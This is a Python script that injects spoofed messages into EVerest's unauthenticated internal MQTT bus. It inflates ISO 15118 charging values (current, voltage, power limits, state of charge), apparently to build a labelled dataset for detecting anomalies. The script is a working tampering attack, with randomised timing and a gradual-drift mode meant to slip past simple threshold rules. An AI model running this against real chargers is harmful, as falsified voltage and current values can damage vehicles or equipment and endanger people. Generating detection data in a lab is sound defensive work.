#!/usr/bin/env python3
"""
A1 MQTT-bus injector: RV01-RV06 (ISO15118-side value tampering, no EVerest
source rebuild). Runs alongside a normal EVerest manager instance and, after
a per-run randomized delay, spoofs the internal EVerest cmd messages that
carry ISO15118 request/response values from evse_manager_1 / ev_manager_1
into iso15118_charger / iso15118_car - the same messages that get echoed
into the actual ISO15118 wire protocol (ChargeParameterDiscoveryRes /
CurrentDemandReq / CurrentDemandRes).

Architecture note (why MQTT, not source patch):
  iso_server.cpp builds outgoing V2G messages from conn->ctx->evse_v2g_data,
  which is populated by *cmd* calls from evse_manager_1 / ev_manager_1 over
  MQTT (e.g. update_dc_present_values, set_dc_params). EVerest's internal
  bus has no publisher authentication, so a message that looks like it came
  from evse_manager_1/ev_manager_1 is trusted and used as-is. Racing a
  spoofed republish in right after the legitimate one (validated: <50ms
  round-trip vs. ~300-700ms CurrentDemand cadence) makes our value "win"
  before the next V2G response/request is built - reproducing what a
  MITM/compromised internal component would achieve, without touching or
  rebuilding EVerest at all.

Usage:
  python3 a1_mqtt_inject.py --prefix everest_attack --rules RV04,RV06
  python3 a1_mqtt_inject.py --rules ALL              # all of RV01-06

Env vars (all optional):
  A1_DELAY_MIN, A1_DELAY_MAX   seconds, randomized delay from process start
                                before injection begins (default 40-100).
                                Randomized so the trigger point isn't a fixed
                                giveaway feature in the resulting dataset.
  A1_RAMP_S                    seconds to linearly ramp mult/delta from
                                neutral to full target (default 0 = instant
                                step). >0 gives the "gradual drift" variant
                                that a naive single-protocol threshold rule
                                can't catch as an obvious discontinuity.
  A1_LABELS_CSV                path to append ground-truth injection labels
                                (default: ./labels.csv next to this script's
                                cwd, or $A1_DATA_DIR/labels.csv if set)
  RV01_MULT .. RV05_MULT       per-rule multiplier (defaults below)
  RV06_DELTA                   RV06 (SoC) additive delta in percentage points

One process instance = one EVerest session's worth of injection state. The
collection orchestrator is expected to start a fresh injector alongside each
fresh manager process (both restart every session cycle), so "time since
this process started" already equals "time since session started" - no
internal session-boundary detection needed.
"""
import argparse, csv, json, os, random, time, uuid
import paho.mqtt.client as mqtt

# ---- RV01-06 field map -----------------------------------------------
# path: dotted list of keys from payload["data"] down to the scalar to tamper.
# kind: "mult" (physical quantity, multiplicative) or "add" (bounded, additive).
# timing:
#   "streaming" - message repeats throughout CurrentDemand (~every 300-500ms),
#                 so a mid-session randomized delay works and gives a clean
#                 "normal, then tampered" split within one session.
#   "early"     - message fires once (or a couple times) during negotiation,
#                 seconds after plugin, and never again. A mid-session delay
#                 would simply miss it - these need a short, near-start delay.
#                 There is no "mid-session pivot" for these; the deception is
#                 baked in from the point the value is first negotiated.
RULES = {
    "RV01": dict(topic="modules/iso15118_car/impl/ev/cmd/set_dc_params",
                 origin="ev_manager_1", path=["args", "EvParameters", "target_current"],
                 kind="mult", timing="early",
                 default_param=float(os.environ.get("RV01_MULT", "1.3")),
                 desc="EVTargetCurrent"),
    "RV02": dict(topic="modules/iso15118_car/impl/ev/cmd/set_dc_params",
                 origin="ev_manager_1", path=["args", "EvParameters", "target_voltage"],
                 kind="mult", timing="early",
                 default_param=float(os.environ.get("RV02_MULT", "1.15")),
                 desc="EVTargetVoltage"),
    "RV03": dict(topic="modules/iso15118_charger/impl/charger/cmd/update_dc_present_values",
                 origin="evse_manager_1", path=["args", "present_voltage_current", "evse_present_voltage"],
                 kind="mult", timing="streaming",
                 default_param=float(os.environ.get("RV03_MULT", "1.1")),
                 desc="EVSEPresentVoltage"),
    "RV04": dict(topic="modules/iso15118_charger/impl/charger/cmd/update_dc_present_values",
                 origin="evse_manager_1", path=["args", "present_voltage_current", "evse_present_current"],
                 kind="mult", timing="streaming",
                 default_param=float(os.environ.get("RV04_MULT", "1.3")),
                 desc="EVSEPresentCurrent"),
    "RV05": dict(topic="modules/iso15118_charger/impl/charger/cmd/set_powersupply_capabilities",
                 origin="evse_manager_1", timing="early",
                 paths=[["args", "capabilities", "max_export_power_W"],
                        ["args", "capabilities", "max_import_power_W"]],
                 kind="mult", default_param=float(os.environ.get("RV05_MULT", "1.2")),
                 desc="EVSEMaxPower"),
    "RV06": dict(topic="modules/iso15118_car/impl/ev/cmd/update_soc",
                 origin="ev_manager_1", path=["args", "SoC"],
                 kind="add", timing="early",
                 default_param=float(os.environ.get("RV06_DELTA", "8.0")), clamp=(0.0, 100.0),
                 desc="EVSOC"),
}
# RV06 was observed to update on a slow/unpredictable cadence (sometimes just
# once early, sometimes periodically later) - treating it as "early" is the
# safe default so it isn't missed; override via RV06_TIMING=streaming if a
# given EVerest/Josev build is confirmed to update SoC continuously.
if os.environ.get("RV06_TIMING") == "streaming":
    RULES["RV06"]["timing"] = "streaming"


def get_path(d, path):
    for k in path:
        d = d[k]
    return d


def set_path(d, path, value):
    for k in path[:-1]:
        d = d[k]
    d[path[-1]] = value


class Injector:
    def __init__(self, args):
        self.rule_ids = list(RULES) if args.rules == "ALL" else args.rules.split(",")
        self.prefix = args.prefix
        self.t0 = time.time()
        # streaming rules (RV03/RV04/[RV06 override]): mid-session trigger
        self.delay_s = random.uniform(
            float(os.environ.get("A1_DELAY_MIN", "40")),
            float(os.environ.get("A1_DELAY_MAX", "100")))
        # early rules (RV01/RV02/RV05/RV06 default): these messages fire once
        # near session start and never repeat, so the delay just needs to be
        # short enough not to miss the only occurrence - not a stealth pivot.
        self.delay_early_s = random.uniform(
            float(os.environ.get("A1_DELAY_EARLY_MIN", "0")),
            float(os.environ.get("A1_DELAY_EARLY_MAX", "3")))
        self.ramp_s = float(os.environ.get("A1_RAMP_S", "0"))
        self.injected_ids = set()
        self.labels_csv = os.environ.get(
            "A1_LABELS_CSV",
            os.path.join(os.environ.get("A1_DATA_DIR", "."), "labels.csv"))
        self.session_id = str(uuid.uuid4())[:8]
        self.triggered = set()  # rule_ids we've already logged a "trigger start" line for

        # group active rules by the topic they live on, since RV01/RV02 and
        # RV03/RV04 share one topic each - one MQTT message may need >1 field
        # tampered before a single republish.
        self.by_topic = {}
        for rid in self.rule_ids:
            rule = RULES[rid]
            self.by_topic.setdefault(rule["topic"], []).append(rid)

        print(f"[a1-inject] session={self.session_id} rules={self.rule_ids} "
              f"streaming_delay={self.delay_s:.1f}s early_delay={self.delay_early_s:.1f}s "
              f"ramp={self.ramp_s}s prefix={self.prefix}", flush=True)

    def log_label(self, rv_id, before, after, detail=""):
        newfile = not os.path.exists(self.labels_csv)
        with open(self.labels_csv, "a", newline="") as f:
            w = csv.writer(f)
            if newfile:
                w.writerow(["timestamp", "session_id", "rv_id", "field", "before", "after", "detail"])
            w.writerow([time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime()), self.session_id,
                        rv_id, RULES[rv_id]["desc"], before, after, detail])

    def delay_for(self, rid):
        return self.delay_early_s if RULES[rid]["timing"] == "early" else self.delay_s

    def factor(self, rid):
        """0..1 ramp progress since trigger; 1.0 if A1_RAMP_S==0 (instant step)."""
        elapsed_since_trigger = time.time() - self.t0 - self.delay_for(rid)
        if self.ramp_s <= 0 or RULES[rid]["timing"] == "early":
            return 1.0  # no ramp for one-shot negotiation-time fields
        return max(0.0, min(1.0, elapsed_since_trigger / self.ramp_s))

    def tamper_value(self, rid, real_value):
        rule = RULES[rid]
        f = self.factor(rid)
        if rule["kind"] == "mult":
            live_mult = 1.0 + (rule["default_param"] - 1.0) * f
            return round(real_value * live_mult, 4)
        else:  # add
            live_delta = rule["default_param"] * f
            lo, hi = rule["clamp"]
            return round(max(lo, min(hi, real_value + live_delta)), 4)

    def on_connect(self, client, userdata, flags, rc, properties=None):
        print(f"[a1-inject] connected rc={rc}", flush=True)
        for topic in self.by_topic:
            full = f"{self.prefix}/{topic}"
            client.subscribe(full)
            print(f"[a1-inject] subscribed {full}  (rules: {self.by_topic[topic]})", flush=True)

    def on_message(self, client, userdata, msg):
        try:
            payload = json.loads(msg.payload.decode())
        except Exception:
            return
        data = payload.get("data", {})
        msg_id = data.get("id")
        if msg_id in self.injected_ids:
            return  # our own spoofed message coming back - never re-inject (feedback-loop guard)

        # figure out which topic this is (strip prefix)
        topic_suffix = msg.topic[len(self.prefix) + 1:]
        rule_ids = self.by_topic.get(topic_suffix, [])
        if not rule_ids:
            return

        elapsed = time.time() - self.t0

        changed = False
        details = []
        for rid in rule_ids:
            rule = RULES[rid]
            if elapsed < self.delay_for(rid):
                continue  # this specific rule not triggered yet
            if data.get("origin") != rule["origin"]:
                continue
            paths = rule.get("paths", [rule.get("path")])
            for path in paths:
                try:
                    real_value = get_path(data, path)
                except (KeyError, TypeError):
                    continue
                if rule["kind"] == "mult" and real_value <= 0:
                    continue  # nothing meaningful to scale (e.g. current still 0 pre-charge)
                fake_value = self.tamper_value(rid, real_value)
                set_path(data, path, fake_value)
                changed = True
                details.append((rid, real_value, fake_value))
                if rid not in self.triggered:
                    self.triggered.add(rid)
                    print(f"[a1-inject] *** {rid} ({rule['desc']}) TRIGGERED at t={elapsed:.1f}s ***", flush=True)

        if not changed:
            return

        new_id = str(uuid.uuid4())
        data["id"] = new_id
        self.injected_ids.add(new_id)
        client.publish(msg.topic, json.dumps(payload))
        for rid, before, after in details:
            self.log_label(rid, before, after, detail=f"t={elapsed:.1f}s ramp_factor={self.factor(rid):.2f}")
        print(f"[a1-inject] t={elapsed:.1f}s " +
              ", ".join(f"{rid}:{b}->{a}" for rid, b, a in details), flush=True)

    def run(self):
        client = mqtt.Client(callback_api_version=mqtt.CallbackAPIVersion.VERSION2)
        client.on_connect = self.on_connect
        client.on_message = self.on_message
        client.connect("localhost", 1883, 60)
        client.loop_forever()


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--prefix", default="everest")
    parser.add_argument("--rules", default="ALL",
                         help="comma list of RV01..RV06, or ALL")
    args = parser.parse_args()
    Injector(args).run()
